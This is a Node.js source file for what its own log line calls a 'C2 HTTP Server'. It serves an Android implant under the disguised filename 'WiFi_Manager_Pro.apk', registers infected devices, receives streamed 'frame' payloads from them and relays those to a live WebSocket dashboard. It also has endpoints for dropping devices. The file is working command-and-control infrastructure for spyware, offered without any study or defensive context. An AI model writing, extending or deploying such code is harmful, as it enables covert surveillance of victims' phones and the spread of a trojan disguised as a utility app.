const http = require('http');
const fs = require('fs');
const path = require('path');
const WebSocket = require('ws');

const clients = {};
let latestDevice = null;

const server = http.createServer((req, res) => {
    if (req.url === '/') {
        fs.readFile(path.join(__dirname, 'index.html'), (err, data) => {
            res.writeHead(200, {'Content-Type': 'text/html'});
            res.end(data || 'No dashboard');
        });
    } else if (req.url === '/download') {
        fs.readFile(path.join(__dirname, 'implant.apk'), (err, data) => {
            if (err) { res.writeHead(404); res.end(); return; }
            res.writeHead(200, {
                'Content-Type': 'application/vnd.android.package-archive',
                'Content-Disposition': 'attachment; filename="WiFi_Manager_Pro.apk"'
            });
            res.end(data);
        });
    } else { res.writeHead(404); res.end(); }
});

server.on('request', (req, res) => {
    if (req.method === 'POST' && req.url === '/register') {
        let body = '';
        req.on('data', d => body += d);
        req.on('end', () => {
            try {
                const info = JSON.parse(body);
                const id = (info.device || 'Device') + '_' + Date.now();
                clients[id] = info;
                latestDevice = id;
                broadcast({ type: 'new_device', id, info });
                res.writeHead(200); res.end(JSON.stringify({ id }));
            } catch (e) { res.writeHead(400); res.end(); }
        });
        return;
    }
    if (req.method === 'POST' && req.url === '/frame') {
        let body = '';
        req.on('data', d => body += d);
        req.on('end', () => {
            try {
                const data = JSON.parse(body);
                if (latestDevice) broadcast({ type: 'frame', id: latestDevice, payload: data.payload });
                res.writeHead(200); res.end('ok');
            } catch (e) { res.writeHead(400); res.end(); }
        });
        return;
    }
    if (req.method === 'POST' && req.url.startsWith('/kill/')) {
        const id = req.url.split('/')[2];
        if (clients[id]) {
            delete clients[id];
            broadcast({ type: 'device_offline', id });
            res.end('Killed');
        } else { res.end('Not found'); }
        return;
    }
});

const wss = new WebSocket.Server({ server });
wss.on('connection', (ws) => {
    ws.on('error', () => {});
});

function broadcast(obj) {
    const str = JSON.stringify(obj);
    wss.clients.forEach(c => {
        if (c.readyState === WebSocket.OPEN) c.send(str);
    });
}

const PORT = process.env.PORT || 8080;
server.listen(PORT, '0.0.0.0', () => {
    console.log('C2 HTTP Server listening on ' + PORT);
});
